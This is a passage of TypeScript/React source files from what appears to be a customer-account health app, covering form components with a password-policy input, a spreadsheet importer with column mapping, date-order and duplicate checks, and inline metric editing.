      <button type="submit" className="sr-only" tabIndex={-1}>Apply filters</button>
      {active && <button type="button" onClick={clear} className="btn-ghost">Clear</button>}
      <span aria-live="polite" className="text-xs text-slate-400">{pending ? "Updating…" : ""}</span>
    </form>
  );
}
```

### components/forms.tsx

101 lines

```tsx
"use client";
import { useActionState, useEffect, useRef, useState } from "react";
import { useFormStatus } from "react-dom";
import type { ActionResult } from "@/lib/types";
import { PASSWORD_POLICY_MESSAGE, PASSWORD_RULES, isStrongPassword } from "@/lib/password-policy";

/**
 * Password field for create / set / change flows. Lists the policy underneath with live ticks and
 * blocks form submission (native validity) until every rule passes. With `optional`, an empty
 * value is allowed (server generates a compliant temporary password).
 */
export function PasswordInput({
  name, label, optional = false, type = "password", id, autoComplete = "new-password",
}: { name: string; label: string; optional?: boolean; type?: "password" | "text"; id?: string; autoComplete?: string }) {
  const [value, setValue] = useState("");
  const ref = useRef<HTMLInputElement>(null);
  const inputId = id ?? `pw-${name}`;
  useEffect(() => {
    const ok = (optional && value === "") || isStrongPassword(value);
    ref.current?.setCustomValidity(ok ? "" : PASSWORD_POLICY_MESSAGE);
  }, [value, optional]);
  useEffect(() => {
    // follow ActionForm's reset() after a successful submit
    const form = ref.current?.form;
    if (!form) return;
    const onReset = () => setValue("");
    form.addEventListener("reset", onReset);
    return () => form.removeEventListener("reset", onReset);
  }, []);
  return (
    <div>
      <label className="label" htmlFor={inputId}>{label}</label>
      <input
        ref={ref} id={inputId} name={name} type={type} className="input" autoComplete={autoComplete}
        required={!optional} value={value} onChange={(e) => setValue(e.target.value)}
        aria-describedby={`${inputId}-rules`}
      />
      <ul id={`${inputId}-rules`} className="mt-1.5 space-y-0.5 text-xs">
        {PASSWORD_RULES.map((r) => {
          const met = r.test(value);
          return (
            <li key={r.id} className={met ? "text-emerald-700" : "text-slate-500"}>
              <span aria-hidden="true">{met ? "✓" : "•"}</span> {r.label}
            </li>
          );
        })}
      </ul>
      {optional && <p className="mt-1 text-xs text-slate-400">Leave blank to generate a compliant temporary password.</p>}
    </div>
  );
}

type Act = (prev: ActionResult, fd: FormData) => Promise<ActionResult>;

export function ActionForm({
  action, children, className, resetOnSuccess = false, id,
}: { action: Act; children: React.ReactNode; className?: string; resetOnSuccess?: boolean; id?: string }) {
  const [state, formAction] = useActionState(action, null);
  const ref = useRef<HTMLFormElement>(null);
  useEffect(() => {
    if (resetOnSuccess && state?.ok) ref.current?.reset();
  }, [state, resetOnSuccess]);
  return (
    <form ref={ref} id={id} action={formAction} className={className}>
      {children}
      {state?.error && <p className="mt-2 text-sm text-rose-600">{state.error}</p>}
      {state?.ok && <p className="mt-2 text-sm text-emerald-700 whitespace-pre-wrap">{state.ok}</p>}
    </form>
  );
}

export function Submit({ children, className = "btn-primary", pendingText }: { children: React.ReactNode; className?: string; pendingText?: string }) {
  const { pending } = useFormStatus();
  return (
    <button type="submit" className={className} disabled={pending}>
      {pending ? pendingText ?? "Working…" : children}
    </button>
  );
}

/** Two-step confirm without browser dialogs. First click arms, second click submits. */
export function ConfirmSubmit({ children, className = "btn-danger", confirmText = "Click again to confirm" }: { children: React.ReactNode; className?: string; confirmText?: string }) {
  const [armed, setArmed] = useState(false);
  const { pending } = useFormStatus();
  return (
    <button
      type="submit"
      disabled={pending}
      className={armed ? className + " ring-2 ring-offset-1 ring-rose-400" : className}
      onClick={(e) => {
        if (!armed) {
          e.preventDefault();
          setArmed(true);
          setTimeout(() => setArmed(false), 4000);
        }
      }}
    >
      {pending ? "Working…" : armed ? confirmText : children}
    </button>
  );
}
```

### components/importer.tsx

410 lines

```tsx
"use client";
import { useEffect, useMemo, useState, useTransition } from "react";
import { useRouter } from "next/navigation";
import * as XLSX from "@e965/xlsx";
import { importAccountsAction, type ImportResult, type ImportRow } from "@/app/actions/import";
import { createMetricAction } from "@/app/actions/config";
import { createLookupAction } from "@/app/actions/org";
import { MetricFields, type MetricFormDefaults } from "./metric-form";
import { FORMAT_LABEL } from "@/lib/metric-utils";
import { excelSerialToIso, parseCalendarDate, type DateOrder } from "@/lib/dates";
import { dupKey } from "@/lib/text-input";
import type { Metric, MetricFormat } from "@/lib/types";

interface M { id: number; name: string; format: MetricFormat }
interface Opt { id: number; name: string; email?: string }
/** v: value, w: text as shown in the spreadsheet, d: calendar date (YYYY-MM-DD) for a date-formatted cell */
type Cell = { v: unknown; w?: string; d?: string };
type Target = "" | "name" | "owner" | "bu" | "renewal" | "parent" | "segment" | `m:${number}`;

const norm = (s: string) => s.toLowerCase().replace(/[^a-z0-9]/g, "");

function guessTarget(header: string, metrics: M[]): Target {
  const h = norm(header);
  const m = metrics.find((x) => norm(x.name) === h);
  if (m) return `m:${m.id}`;
  if (["accountname", "account", "customer", "customername", "company", "client", "clientname"].includes(h)) return "name";
  if (["accountowner", "owner", "csm", "accountowneremail", "owneremail", "accountmanager"].includes(h)) return "owner";
  if (["parentaccountname", "parentaccount", "parent", "parentcompany", "parentname"].includes(h)) return "parent";
  if (["childsegmentlabel", "childsegment", "segmentlabel", "slice", "childslice"].includes(h)) return "segment";
  if (["businessunit", "internalbusinessunit", "bu", "team", "region", "pod"].includes(h)) return "bu";
  if (["renewaldate", "renewal", "contractend", "contractenddate"].includes(h)) return "renewal";
  return "";
}

/** Renewal cell as text for the server: an Excel date cell as YYYY-MM-DD, anything else as typed. */
function renewalText(c: Cell | undefined): string | null {
  if (!c || c.v == null || String(c.v).trim() === "") return null;
  return c.d ?? String(c.v).trim();
}

function guessMetric(header: string, values: Cell[]): MetricFormDefaults {
  const vals = values.map((c) => c.v).filter((v) => v !== null && v !== undefined && String(v).trim() !== "");
  const ws = values.map((c) => c.w ?? "").filter(Boolean);
  const strs = vals.map((v) => String(v).trim());
  const lower = new Set(strs.map((s) => s.toLowerCase()));
  let format: MetricFormat = "number";
  let options: string[] = [];
  if (strs.length && [...lower].every((s) => ["yes", "no", "y", "n", "true", "false"].includes(s))) format = "boolean";
  else if (vals.length && vals.every((v) => typeof v === "number" || !isNaN(Number(String(v).replace(/[,$%\s]/g, ""))))) {
    if (/%|rate|percent|pct/i.test(header) || ws.some((w) => w.trim().endsWith("%"))) format = "percent";
    else if (/arr|mrr|revenue|\$|amount|value|acv/i.test(header) || ws.some((w) => w.includes("$"))) format = "currency";
  } else {
    format = "picklist";
    options = [...new Set(strs)].slice(0, 25);
  }
  const lowerBetter = /attrition|churn|escalation|ticket|incident|days overdue|risk/i.test(header);
  return {
    name: header.replace(/\s*\((%|#|\$)\)\s*$/, "").trim(), format, options,
    kind: format === "picklist" || format === "boolean" ? "qualitative" : "quantitative",
    direction: lowerBetter ? "lower" : "higher", editable_by: format === "picklist" || format === "boolean" ? "csm" : "admin",
  };
}

export function Importer({ metrics: initialMetrics, users, bus: initialBus }: { metrics: M[]; users: Opt[]; bus: Opt[] }) {
  const router = useRouter();
  const [metrics, setMetrics] = useState(initialMetrics);
  const [bus, setBus] = useState(initialBus);
  const [fileName, setFileName] = useState("");
  const [wb, setWb] = useState<XLSX.WorkBook | null>(null);
  const [sheet, setSheet] = useState("");
  const [headers, setHeaders] = useState<string[]>([]);
  const [rows, setRows] = useState<Cell[][]>([]);
  const [map, setMap] = useState<Target[]>([]);
  const [ownerMap, setOwnerMap] = useState<Record<string, string>>({});
  const [buMap, setBuMap] = useState<Record<string, string>>({});
  const [defaultOwner, setDefaultOwner] = useState("");
  const [defaultBu, setDefaultBu] = useState("");
  const [blankClears, setBlankClears] = useState(false);
  const [creating, setCreating] = useState<number | null>(null);
  const [createErr, setCreateErr] = useState("");
  const [result, setResult] = useState<ImportResult | null>(null);
  const [parseErr, setParseErr] = useState("");
  const [dateOrder, setDateOrder] = useState<DateOrder | "">("");
  const [lines, setLines] = useState<number[]>([]); // spreadsheet row number of each data row
  const [dupChoice, setDupChoice] = useState<Record<string, number | "skip">>({});
  const [pending, start] = useTransition();
  // pick up server-side changes (new units / metrics) after router.refresh()
  useEffect(() => setBus(initialBus), [initialBus]);
  useEffect(() => setMetrics(initialMetrics), [initialMetrics]);

  function loadSheet(book: XLSX.WorkBook, name: string, ms = metrics) {
    const ws = book.Sheets[name];
    const ref = ws["!ref"];
    if (!ref) { setHeaders([]); setRows([]); return; }
    const range = XLSX.utils.decode_range(ref);
    const date1904 = !!book.Workbook?.WBProps?.date1904;
    const grid: Cell[][] = [];
    for (let r = range.s.r; r <= range.e.r; r++) {
      const row: Cell[] = [];
      for (let c = range.s.c; c <= range.e.c; c++) {
        const cell = ws[XLSX.utils.encode_cell({ r, c })] as XLSX.CellObject | undefined;
        const v: unknown = cell?.v ?? null;
        // a real Excel date is a day number: turn it into the calendar date it shows, with no time zone
        // involved (the old local-time conversion saved dates a day early for users in India)
        let d: string | undefined;
        if (cell?.t === "n" && typeof v === "number" && cell.z && XLSX.SSF.is_date(cell.z)) d = excelSerialToIso(v + (date1904 ? 1462 : 0)) ?? undefined;
        row.push({ v, w: cell?.w, d });
      }
      grid.push(row);
    }
    const hdr = (grid[0] ?? []).map((c, i) => (c.v == null || String(c.v).trim() === "" ? `Column ${i + 1}` : String(c.v).trim()));
    const keep = grid.map((r, i) => i > 0 && r.some((c) => c.v !== null && String(c.v).trim() !== ""));
    const body = grid.filter((_, i) => keep[i]);
    setLines(grid.map((_, i) => range.s.r + i + 1).filter((_, i) => keep[i]));
    setDupChoice({});
    setSheet(name);
    setHeaders(hdr);
    setRows(body);
    setMap(hdr.map((h) => guessTarget(h, ms)));
    setResult(null);
    setDateOrder("");
  }

  async function onFile(f: File | undefined) {
    setParseErr(""); setResult(null);
    if (!f) return;
    try {
      const buf = await f.arrayBuffer();
      // dates stay day numbers (cellDates off); CSV text is kept as typed (raw) so 03/04/2027 is not guessed as US
      const book = XLSX.read(buf, { type: "array", cellDates: false, cellNF: true, raw: /\.csv$/i.test(f.name) }); // cellNF: keep number formats to spot date cells
      setWb(book);
      setFileName(f.name);
      loadSheet(book, book.SheetNames[0]);
    } catch (e) {
      setParseErr(`Could not read file: ${(e as Error).message}`);
    }
  }

  const col = (t: Target) => map.indexOf(t);
  const nameCol = col("name"), ownerCol = col("owner"), buCol = col("bu"), renewalCol = col("renewal"), parentCol = col("parent"), segCol = col("segment");

  const distinct = (c: number) => (c < 0 ? [] : [...new Set(rows.map((r) => String(r[c]?.v ?? "").trim()).filter(Boolean))].sort());
  const ownerVals = useMemo(() => distinct(ownerCol), [rows, ownerCol]); // eslint-disable-line react-hooks/exhaustive-deps
  const buVals = useMemo(() => distinct(buCol), [rows, buCol]); // eslint-disable-line react-hooks/exhaustive-deps

  const ownerFor = (val: string) => {
    if (ownerMap[val] !== undefined) return ownerMap[val];
    const n = val.toLowerCase();
    const u = users.find((x) => x.email?.toLowerCase() === n || x.name.toLowerCase() === n);
    return u ? String(u.id) : "";
  };
  const buFor = (val: string) => {
    if (buMap[val] !== undefined) return buMap[val];
    const b = bus.find((x) => x.name.toLowerCase() === val.toLowerCase());
    return b ? String(b.id) : "";
  };

  async function createBu(val: string) {
    const fd = new FormData();
    fd.set("name", val);
    await createLookupAction("business_units", null, fd);
    // refetch by reloading page data
    router.refresh();
    setBus((b) => (b.some((x) => x.name.toLowerCase() === val.toLowerCase()) ? b : [...b, { id: -1, name: val }]));
  }

  function build(): ImportRow[] {
    return rows.flatMap((r, i) => {
      if (dupExcluded.has(i)) return [];
      const row: ImportRow = { name: String(r[nameCol]?.v ?? "").trim(), line: lines[i], metrics: {} };
      if (ownerCol >= 0) {
        const raw = String(r[ownerCol]?.v ?? "").trim();
        const id = raw ? ownerFor(raw) : defaultOwner;
        row.ownerId = id ? Number(id) : null;
      } else if (defaultOwner) row.ownerId = Number(defaultOwner);
      if (buCol >= 0) {
        const raw = String(r[buCol]?.v ?? "").trim();
        const id = raw ? buFor(raw) : defaultBu;
        row.buId = id && id !== "-1" ? Number(id) : null;
      } else if (defaultBu) row.buId = Number(defaultBu);
      if (renewalCol >= 0) row.renewal = renewalText(r[renewalCol]);
      if (parentCol >= 0) { const v = String(r[parentCol]?.v ?? "").trim(); row.parentName = v || null; }
      if (segCol >= 0) { const v = String(r[segCol]?.v ?? "").trim(); row.childSegment = v || null; }
      map.forEach((t, c) => {
        if (t.startsWith("m:")) row.metrics[t.slice(2)] = { v: r[c]?.v ?? null, w: r[c]?.w };
      });
      return [row];
    });
  }

  // renewal dates: which ones could be read two ways, and which are not dates at all
  const dateCheck = useMemo(() => {
    const ambiguous: { line: number; text: string }[] = [], invalid: { line: number; text: string; error: string }[] = [];
    const sample: { line: number; text: string; date: string }[] = [];
    if (renewalCol >= 0) rows.forEach((r, i) => {
      const text = renewalText(r[renewalCol]);
      if (!text) return;
      const p = parseCalendarDate(text, dateOrder || undefined);
      if ("date" in p) { if (sample.length < 3) sample.push({ line: i + 2, text: r[renewalCol]?.w ?? text, date: p.date }); }
      else if (p.ambiguous) ambiguous.push({ line: i + 2, text });
      else invalid.push({ line: i + 2, text, error: p.error });
    });
    const everAmbiguous = renewalCol >= 0 && rows.some((r) => { const t = renewalText(r[renewalCol]); const p = t ? parseCalendarDate(t) : null; return !!p && "ambiguous" in p && !!p.ambiguous; });
    return { ambiguous, invalid, sample, everAmbiguous };
  }, [rows, renewalCol, dateOrder]);
  const needsDateOrder = dateCheck.everAmbiguous && !dateOrder;

  // the same account more than once in the file: never merged, the user picks the row to keep
  const dupGroups = useMemo(() => {
    if (nameCol < 0) return [] as { key: string; name: string; idx: number[] }[];
    const g = new Map<string, number[]>();
    rows.forEach((r, i) => { const k = dupKey(r[nameCol]?.v); if (k) g.set(k, [...(g.get(k) ?? []), i]); });
    return [...g.entries()].filter(([, idx]) => idx.length > 1).map(([key, idx]) => ({ key, name: String(rows[idx[0]][nameCol]?.v ?? "").trim(), idx }));
  }, [rows, nameCol]);
  const dupExcluded = new Set<number>();
  for (const grp of dupGroups) { const c = dupChoice[grp.key]; grp.idx.forEach((i) => { if (c === undefined || c === "skip" || c !== i) dupExcluded.add(i); }); }
  const dupOpen = dupGroups.filter((grp) => dupChoice[grp.key] === undefined).length;
  const chooseAll = (pick: "first" | "last" | "skip") =>
    setDupChoice(Object.fromEntries(dupGroups.map((grp) => [grp.key, pick === "skip" ? "skip" : pick === "first" ? grp.idx[0] : grp.idx[grp.idx.length - 1]])));
  const rowSummary = (r: Cell[]) => map.map((t, c) => (t && c !== nameCol ? `${headers[c]}: ${(r[c]?.w ?? String(r[c]?.v ?? "")) || "(blank)"}` : null)).filter(Boolean).slice(0, 6).join(" · ");

  const unmatchedOwners = ownerVals.filter((v) => !ownerFor(v));
  const unmatchedBus = buVals.filter((v) => !buFor(v) || buFor(v) === "-1");

  return (
    <div className="space-y-6">
      <div className="card">
        <h2 className="h2 mb-2">1 · Choose a file</h2>
        <input type="file" accept=".xlsx,.xls,.csv" onChange={(e) => onFile(e.target.files?.[0])} className="text-sm" />
        {parseErr && <p className="mt-2 text-sm text-rose-600">{parseErr}</p>}
        {wb && wb.SheetNames.length > 1 && (
          <div className="mt-3 flex items-center gap-2 text-sm">Sheet:
            <select className="input w-56" value={sheet} onChange={(e) => loadSheet(wb, e.target.value)}>{wb.SheetNames.map((s) => <option key={s}>{s}</option>)}</select>
          </div>
        )}
        {fileName && <p className="muted mt-2">{fileName}: {rows.length} data row(s), {headers.length} column(s).</p>}
      </div>

      {headers.length > 0 && (
        <div className="card">
          <h2 className="h2 mb-1">2 · Map columns</h2>
          <p className="muted mb-3">Columns are auto-matched by name. Unmapped columns are ignored, or turn one into a new custom metric.</p>
          <table className="table">
            <thead><tr><th>Spreadsheet column</th><th>Sample values</th><th className="w-80">Maps to</th></tr></thead>
            <tbody>
              {headers.map((h, i) => (
                <tr key={i}>
                  <td className="font-medium">{h}</td>
                  <td className="max-w-xs truncate text-xs text-slate-500">{rows.slice(0, 3).map((r) => r[i]?.w ?? String(r[i]?.v ?? "")).join(" · ")}</td>
                  <td>
                    <div className="flex gap-2">
                      <select className="input" value={map[i]} onChange={(e) => setMap(map.map((m, j) => (j === i ? (e.target.value as Target) : m)))}>
                        <option value="">— Ignore —</option>
                        <optgroup label="Account fields">
                          <option value="name" disabled={nameCol >= 0 && nameCol !== i}>Account Name</option>
                          <option value="owner" disabled={ownerCol >= 0 && ownerCol !== i}>Account Owner</option>
                          <option value="bu" disabled={buCol >= 0 && buCol !== i}>Internal Business Unit</option>
                          <option value="renewal" disabled={renewalCol >= 0 && renewalCol !== i}>Renewal Date</option>
                        </optgroup>
                        <optgroup label="Customer account hierarchy">
                          <option value="parent" disabled={parentCol >= 0 && parentCol !== i}>Parent Account Name</option>
                          <option value="segment" disabled={segCol >= 0 && segCol !== i}>Child Segment Label</option>
                        </optgroup>
                        <optgroup label="Metrics">
                          {metrics.map((m) => <option key={m.id} value={`m:${m.id}`} disabled={col(`m:${m.id}`) >= 0 && col(`m:${m.id}`) !== i}>{m.name} · {FORMAT_LABEL[m.format]}</option>)}
                        </optgroup>
                      </select>
                      {!map[i] && <button type="button" className="btn-secondary whitespace-nowrap" onClick={() => { setCreating(i); setCreateErr(""); }}>+ New metric</button>}
                    </div>
                    {creating === i && (
                      <form className="mt-3 rounded-md border border-indigo-200 bg-indigo-50/50 p-3" onSubmit={async (e) => {
                        e.preventDefault();
                        const r = await createMetricAction(null, new FormData(e.currentTarget));
                        if (r?.error) { setCreateErr(r.error); return; }
                        if (r && "metric" in r && r.metric) {
                          const nm = r.metric as Metric;
                          setMetrics((ms) => [...ms, { id: nm.id, name: nm.name, format: nm.format }]);
                          setMap((mp) => mp.map((m, j) => (j === i ? (`m:${nm.id}` as Target) : m)));
                          setCreating(null);
                        }
                      }}>
                        <MetricFields d={guessMetric(h, rows.map((r) => r[i] ?? { v: null }))} />
                        {createErr && <p className="mt-2 text-sm text-rose-600">{createErr}</p>}
                        <div className="mt-2 flex gap-2"><button className="btn-primary">Create &amp; map</button><button type="button" className="btn-ghost" onClick={() => setCreating(null)}>Cancel</button></div>
                      </form>
                    )}
                  </td>
                </tr>
              ))}
            </tbody>
          </table>

          <div className="mt-6 grid gap-6 md:grid-cols-2">
            <div>
              <h3 className="mb-2 text-sm font-semibold">Account Owner {ownerCol < 0 ? "(no column mapped: apply to all rows)" : "values → users"}</h3>
              {ownerCol < 0 ? (
                <select className="input" value={defaultOwner} onChange={(e) => setDefaultOwner(e.target.value)}>
                  <option value="">Leave unchanged / unassigned</option>{users.map((u) => <option key={u.id} value={u.id}>{u.name}</option>)}
                </select>
              ) : (
                <div className="max-h-64 space-y-1 overflow-y-auto">
                  {ownerVals.map((v) => (
                    <div key={v} className="flex items-center gap-2 text-sm">
                      <span className="w-48 truncate" title={v}>{v}</span>
                      <select className={`input ${!ownerFor(v) ? "border-amber-400" : ""}`} value={ownerFor(v)} onChange={(e) => setOwnerMap({ ...ownerMap, [v]: e.target.value })}>
                        <option value="">Unassigned</option>{users.map((u) => <option key={u.id} value={u.id}>{u.name} ({u.email})</option>)}
                      </select>
                    </div>
                  ))}
                  {unmatchedOwners.length > 0 && <p className="text-xs text-amber-700">{unmatchedOwners.length} owner value(s) not matched to an active user.</p>}
                </div>
              )}
            </div>
            <div>
              <h3 className="mb-2 text-sm font-semibold">Internal Business Unit {buCol < 0 ? "(no column mapped: apply to all rows)" : "values → units"}</h3>
              {buCol < 0 ? (
                <select className="input" value={defaultBu} onChange={(e) => setDefaultBu(e.target.value)}>
                  <option value="">Leave unchanged / none</option>{bus.filter((b) => b.id > 0).map((b) => <option key={b.id} value={b.id}>{b.name}</option>)}
                </select>
              ) : (
                <div className="max-h-64 space-y-1 overflow-y-auto">
                  {buVals.map((v) => (
                    <div key={v} className="flex items-center gap-2 text-sm">
                      <span className="w-40 truncate" title={v}>{v}</span>
                      <select className={`input ${!buFor(v) ? "border-amber-400" : ""}`} value={buFor(v) === "-1" ? "" : buFor(v)} onChange={(e) => setBuMap({ ...buMap, [v]: e.target.value })}>
                        <option value="">None</option>{bus.filter((b) => b.id > 0).map((b) => <option key={b.id} value={b.id}>{b.name}</option>)}
                      </select>
                      {!buFor(v) && <button type="button" className="text-xs text-indigo-600 hover:underline whitespace-nowrap" onClick={() => createBu(v)}>create unit</button>}
                      {buFor(v) === "-1" && <span className="text-xs text-slate-400">created, refreshing…</span>}
                    </div>
                  ))}
                </div>
              )}
            </div>
          </div>
          <label className="mt-4 flex items-center gap-2 text-sm"><input type="checkbox" checked={blankClears} onChange={(e) => setBlankClears(e.target.checked)} /> Blank cells clear existing values (default: blanks are ignored)</label>
        </div>
      )}

      {headers.length > 0 && (
        <div className="card">
          <h2 className="h2 mb-2">3 · Import</h2>
          <p className="muted mb-3">Accounts are matched by name (case-insensitive): existing ones are updated, new ones created. Scores recalculate automatically.
            {parentCol >= 0 && " Rows with a Parent Account Name become Child accounts of that parent (it may be another row in this file); a new child with no owner inherits the parent's CSM."}</p>
          {nameCol < 0 && <p className="mb-2 text-sm text-rose-600">Map a column to Account Name to continue.</p>}
          {dupGroups.length > 0 && (
            <div className="mb-3 rounded-md border border-amber-300 bg-amber-50 p-3 text-sm" data-testid="duplicates">
              <p className="font-medium text-amber-900">{dupGroups.length} account name(s) appear more than once in this file ({dupGroups.reduce((s, g) => s + g.idx.length, 0)} rows). Nothing is merged: choose the row to keep for each{dupOpen ? `, ${dupOpen} still to choose` : ""}.</p>
              <div className="mt-2 flex flex-wrap gap-2 text-xs">
                <button type="button" className="btn-secondary" onClick={() => chooseAll("first")}>Keep the first row of each</button>
                <button type="button" className="btn-secondary" onClick={() => chooseAll("last")}>Keep the last row of each</button>
                <button type="button" className="btn-secondary" onClick={() => chooseAll("skip")}>Skip all duplicated names</button>
              </div>
              <div className="mt-3 max-h-80 space-y-3 overflow-y-auto">
                {dupGroups.slice(0, 200).map((grp) => (
                  <fieldset key={grp.key} className="rounded border border-amber-200 bg-white p-2">
                    <legend className="px-1 text-xs font-semibold text-slate-700">{grp.name}</legend>
                    {grp.idx.map((i) => (
                      <label key={i} className="flex items-start gap-2 py-0.5 text-xs">
                        <input type="radio" name={`dup-${grp.key}`} checked={dupChoice[grp.key] === i} onChange={() => setDupChoice({ ...dupChoice, [grp.key]: i })} aria-label={`Keep row ${lines[i]} for ${grp.name}`} />
                        <span><strong>Row {lines[i]}</strong> {rowSummary(rows[i])}</span>
                      </label>
                    ))}
                    <label className="flex items-center gap-2 py-0.5 text-xs text-slate-600">
                      <input type="radio" name={`dup-${grp.key}`} checked={dupChoice[grp.key] === "skip"} onChange={() => setDupChoice({ ...dupChoice, [grp.key]: "skip" })} /> Skip all rows for this name
                    </label>
                  </fieldset>
                ))}
                {dupGroups.length > 200 && <p className="text-xs text-amber-800">{dupGroups.length - 200} more: use the buttons above to choose for all.</p>}
              </div>
            </div>
          )}
          {dateCheck.everAmbiguous && (
            <div className="mb-3 rounded-md border border-amber-300 bg-amber-50 p-3 text-sm" data-testid="date-order">
              <p className="font-medium text-amber-900">Some renewal dates can be read two ways, e.g. row {(dateCheck.ambiguous[0] ?? { line: "?" }).line}: &quot;{dateCheck.ambiguous[0]?.text ?? "03/04/2027"}&quot;. How are dates written in this file?</p>
              <select className="input mt-2 w-auto" value={dateOrder} onChange={(e) => setDateOrder(e.target.value as DateOrder | "")} aria-label="Date order in this file">
                <option value="">Choose the date order…</option>
                <option value="dmy">Day first: 03/04/2027 = 3 April 2027 (India, UK)</option>
                <option value="mdy">Month first: 03/04/2027 = 4 March 2027 (US)</option>
              </select>
            </div>
          )}
          {dateCheck.sample.length > 0 && !needsDateOrder && (
            <p className="mb-2 text-xs text-slate-500">Renewal dates will be saved exactly as these calendar dates: {dateCheck.sample.map((x) => `row ${x.line} "${x.text}" → ${x.date}`).join(" · ")}</p>
          )}
          {dateCheck.invalid.length > 0 && (
            <div className="mb-3 rounded-md border border-rose-200 bg-rose-50 p-3 text-xs text-rose-800">
              <p className="font-medium">{dateCheck.invalid.length} row(s) have a renewal date that is not a real date and will be skipped:</p>
              <ul className="mt-1 list-disc pl-5">{dateCheck.invalid.slice(0, 10).map((x) => <li key={x.line}>Row {x.line}: {x.error}</li>)}</ul>
            </div>
          )}
          <button className="btn-primary" disabled={nameCol < 0 || pending || rows.length === 0 || needsDateOrder || dupOpen > 0} onClick={() => start(async () => {
            const r = await importAccountsAction({ fileName, rows: build(), blankClears, dateOrder: dateOrder || undefined });
            setResult(r);
            router.refresh();
          })}>{pending ? "Importing…" : `Import ${rows.length - dupExcluded.size} row(s)`}</button>
          {result?.error && <p className="mt-3 text-sm text-rose-600">{result.error}</p>}
          {result && !result.error && (
            <div className="mt-4 rounded-md bg-emerald-50 p-4 text-sm">
              <p className="font-medium text-emerald-800">Import complete: {result.created} created · {result.updated} updated · {result.unchanged} unchanged · {result.errors?.length ?? 0} issue(s)</p>
              {result.errors && result.errors.length > 0 && (
                <ul className="mt-2 max-h-56 list-disc overflow-y-auto pl-5 text-xs text-amber-800">{result.errors.map((e, i) => <li key={i}>{e}</li>)}</ul>
              )}
            </div>
          )}
        </div>
      )}
    </div>
  );
}
```

### components/inline-metric.tsx

44 lines

```tsx
"use client";
import { useState } from "react";
import { ActionForm, Submit } from "./forms";
import { MetricInput, type MetricLite } from "./metric-input";
import { updateMetricInlineAction } from "@/app/actions/accounts";
import { daysUntil, renewalCountdownText } from "@/lib/renewal";

/**
 * `renewalDate` is passed only for the Days to Renewal metric. While the account has a Renewal
 * Date the value is the countdown: shown with where it comes from, and not editable here (the
 * server refuses it too). Without one, the number can be typed as before.
 */
export function InlineMetric({ accountId, m, display, raw, renewalDate }: { accountId: number; m: MetricLite; display: string; raw: string; renewalDate?: string | null }) {
  const [editing, setEditing] = useState(false);
  const [val, setVal] = useState(raw);
  const countdown = renewalDate !== undefined ? daysUntil(renewalDate) : null;
  if (countdown != null)
    return (
      <span className="inline-flex flex-wrap items-center gap-2" title="Counted from the account's Renewal Date. Change the Renewal Date (Edit account) to change it.">
        <span className={countdown < 0 ? "font-medium text-red-700" : ""}>{countdown}</span>
        <span className="rounded bg-indigo-50 px-1.5 py-0.5 text-xs text-indigo-700">⟳ auto · {renewalCountdownText(countdown)}</span>
      </span>
    );
  if (!m.editable) return <span>{display}</span>;
  if (!editing)
    return (
      <button type="button" onClick={() => { setVal(raw); setEditing(true); }} className="group inline-flex items-center gap-2 rounded px-1 text-left hover:bg-indigo-50">
        <span>{display}</span><span className="text-xs text-indigo-500 opacity-60 group-hover:opacity-100">✎ update</span>
      </button>
    );
  return (
    <ActionForm action={updateMetricInlineAction.bind(null, accountId, m.id)} className="space-y-2">
      <div className="flex flex-wrap items-center gap-2">
        <div className="w-44"><MetricInput key={val} m={m} name="value" defaultValue={val} /></div>
        <input name="note" placeholder="Optional note (kept in audit log)" className="input w-64" />
        <Submit>Save</Submit>
        <button type="button" className="btn-ghost" onClick={() => setEditing(false)}>Cancel</button>
      </div>
      {renewalDate === null && (
        <p className="text-xs text-slate-500">This account has no Renewal Date, so the number stays as typed. Set a Renewal Date (Edit account) and it counts down by itself.</p>
      )}
    </ActionForm>
  );
}
```

### components/metric-form.tsx

38 lines

```tsx
"use client";
import { useState } from "react";
import { FORMAT_LABEL } from "@/lib/metric-utils";
import { CATEGORY_LABEL, METRIC_CATEGORIES } from "@/lib/categories";
import type { MetricFormat } from "@/lib/types";

export interface MetricFormDefaults {
  name?: string; kind?: string; format?: MetricFormat; direction?: string; editable_by?: string; options?: string[]; description?: string; category?: string;
}

/** Field set used by both the registry page and the import "create metric from column" flow. */
export function MetricFields({ d = {} }: { d?: MetricFormDefaults }) {
  const [format, setFormat] = useState<MetricFormat>(d.format ?? "number");
  return (
    <div className="grid gap-3 md:grid-cols-3">
      <div><label className="label">Name</label><input name="name" defaultValue={d.name ?? ""} required className="input" /></div>
      <div><label className="label">Type</label>
        <select name="kind" defaultValue={d.kind ?? "quantitative"} className="input"><option value="quantitative">Quantitative</option><option value="qualitative">Qualitative</option></select></div>
      <div><label className="label">Format / Unit</label>
        <select name="format" value={format} onChange={(e) => setFormat(e.target.value as MetricFormat)} className="input">
          {(Object.keys(FORMAT_LABEL) as MetricFormat[]).map((f) => <option key={f} value={f}>{FORMAT_LABEL[f]}</option>)}
        </select></div>
      <div><label className="label">Goal direction</label>
        <select name="direction" defaultValue={d.direction ?? "higher"} className="input"><option value="higher">Higher is Better</option><option value="lower">Lower is Better</option></select></div>
      <div><label className="label">Editable by</label>
        <select name="editable_by" defaultValue={d.editable_by ?? "admin"} className="input"><option value="admin">Data Import / Admin Only</option><option value="csm">CSM &amp; Manager Updatable</option></select></div>
      <div><label className="label">Category</label>
        <select name="category" defaultValue={d.category ?? "other"} className="input">
          {METRIC_CATEGORIES.map((c) => <option key={c} value={c}>{CATEGORY_LABEL[c]}</option>)}
        </select></div>
      <div className="md:col-span-2"><label className="label">Description</label><input name="description" defaultValue={d.description ?? ""} className="input" /></div>
      {format === "picklist" && (
        <div className="md:col-span-3"><label className="label">Picklist options (comma or newline separated, best → worst)</label>
          <textarea name="options" defaultValue={(d.options ?? []).join(", ")} rows={2} className="input" required /></div>
      )}
    </div>
  );
}
```

### components/metric-input.tsx

27 lines

```tsx
"use client";
import type { MetricFormat } from "@/lib/types";

export interface MetricLite { id: number; name: string; format: MetricFormat; options: string[]; editable: boolean; editable_by: "admin" | "csm" }

export function MetricInput({ m, name, defaultValue, className = "input" }: { m: MetricLite; name: string; defaultValue: string; className?: string }) {
  if (m.format === "picklist")
    return (
      <select name={name} defaultValue={defaultValue} className={className} disabled={!m.editable}>
        <option value="">—</option>
        {m.options.map((o) => <option key={o}>{o}</option>)}
      </select>
    );
  if (m.format === "boolean")
    return (
      <select name={name} defaultValue={defaultValue} className={className} disabled={!m.editable}>
        <option value="">—</option><option>Yes</option><option>No</option>
      </select>
    );
  return (
    <div className="relative">
